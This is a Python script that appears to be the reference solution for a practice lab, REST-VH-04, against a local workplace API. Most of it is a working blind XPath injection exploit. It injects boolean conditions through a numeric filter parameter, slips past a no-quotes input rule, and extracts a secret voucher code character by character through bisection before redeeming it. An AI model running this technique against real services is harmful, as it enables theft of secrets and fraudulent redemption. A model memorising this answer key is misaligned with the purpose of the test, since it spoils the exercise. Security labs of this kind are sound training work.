#!/usr/bin/env python3
"""REST-VH-04 reference solution: skills matrix, injection with no quotes allowed.

1. Sign in to the Workplace API (POST /api/auth/token) as jordan.reyes.
2. List the certification vouchers: one is still available, and the redeem form's code format (length and
   character set) comes with the list.
3. Map the defences of GET /api/v2/skills/matrix: every value passes an input rule (no quote characters, at most 100
   characters), and the answer is only a count, with errors counted as 0.
4. min_level is a number in the filter, so it needs no quote to be followed by more expression:
   9 or CONDITION counts every listed employee with a skill when CONDITION is true, and nobody when it is false.
5. Without quotes there are no string literals, so each character of the voucher code is turned into a number: its
   position in the document's own character set, string-length(substring-before(//charset, CHARACTER)), found by
   bisection with <=.
6. Redeem the voucher with the code.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-VH-04"
USERNAME = "jordan.reyes"
SKILL = "ITIL 4"
MAX_VALUE = 100


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def call(self, method, path, body=None, content_type=None):
        headers = {"Accept": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def json(self, method, path, body=None, content_type=None):
        status, text = self.call(method, path, body, content_type)
        try:
            return status, json.loads(text) if text else {}
        except ValueError:
            return status, {}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)

    api = Client(args.url)
    status, text = api.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                            "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"signed in as {USERNAME}")

    status, listing = api.json("GET", "/api/v2/learning/vouchers")
    vouchers = listing.get("vouchers") or []
    position, voucher = next(((i, v) for i, v in enumerate(vouchers, 1) if v.get("status") == "available"),
                             (0, None))
    code_format = listing.get("code_format") or {}
    charset, length = code_format.get("charset") or "", int(code_format.get("length") or 0)
    if status != 200 or not voucher or not charset:
        finish(False, reason=f"no available voucher or code format (HTTP {status})")
    log(f"available voucher {voucher['id']} ({voucher['course']}), position {position} of {len(vouchers)}; "
        f"codes are {length} characters from {charset}")

    def matrix(skill=SKILL, min_level="1"):
        query = urllib.parse.urlencode({"skill": skill, "min_level": min_level})
        return api.json("GET", f"/api/v2/skills/matrix?{query}")

    status, base = matrix(min_level="2")
    log(f"{SKILL}, advanced or above: HTTP {status}, {base.get('employees')} employees")
    status, quoted = matrix(skill=f"{SKILL}'")
    log(f"a quote in the skill: HTTP {status} {(quoted.get('error') or {}).get('code')}")
    status, nine = matrix(min_level="9")
    log(f"min_level 9: {nine.get('employees')} employees")

    def bit(condition):
        payload = f"9 or {condition}"
        if len(payload) > MAX_VALUE:
            raise SystemExit(f"payload too long: {payload}")
        status, reply = matrix(min_level=payload)
        return status == 200 and int(reply.get("employees") or 0) > 0

    if not bit("1=1") or bit("1=2"):
        status, reply = matrix(min_level="9 or 1=1")
        finish(False, reason=f"min_level is not evaluated as an expression (HTTP {status} "
                             f"{(reply.get('error') or {}).get('code')})")
    log("min_level is evaluated: 9 or 1=1 counts everyone, 9 or 1=2 nobody")

    code_expr = f"//voucher[{position}]/@code"
    if not bit(f"count(//voucher)={len(vouchers)}") or not bit(f"string-length({code_expr})={length}"):
        finish(False, reason="the voucher's code is not where expected")
    if not bit(f"string-length(//charset)={len(charset)}"):
        finish(False, reason="the document has no charset element matching the code format")
    log(f"{code_expr} has {length} characters; //charset holds the {len(charset)}-character set")

    code = ""
    for i in range(1, length + 1):
        index = f"string-length(substring-before(//charset,substring({code_expr},{i},1)))"
        lo, hi = 0, len(charset) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if bit(f"{index}<={mid}"):
                hi = mid
            else:
                lo = mid + 1
        code += charset[lo]
        log(f"character {i}: {charset[lo]}")
    log(f"code {code} ({api.requests} requests so far)")

    status, reply = api.json("POST", f"/api/v2/learning/vouchers/{voucher['id']}/redeem", json.dumps({"code": code}),
                             "application/json")
    if status != 200 or reply.get("status") != "activated":
        finish(False, reason=f"the voucher was not redeemed (HTTP {status})")
    log(f"{voucher['id']} redeemed: {reply.get('course')}")
    finish(True, voucher=voucher["id"], code=code, status=reply.get("status"), requests=api.requests)


if __name__ == "__main__":
    main()
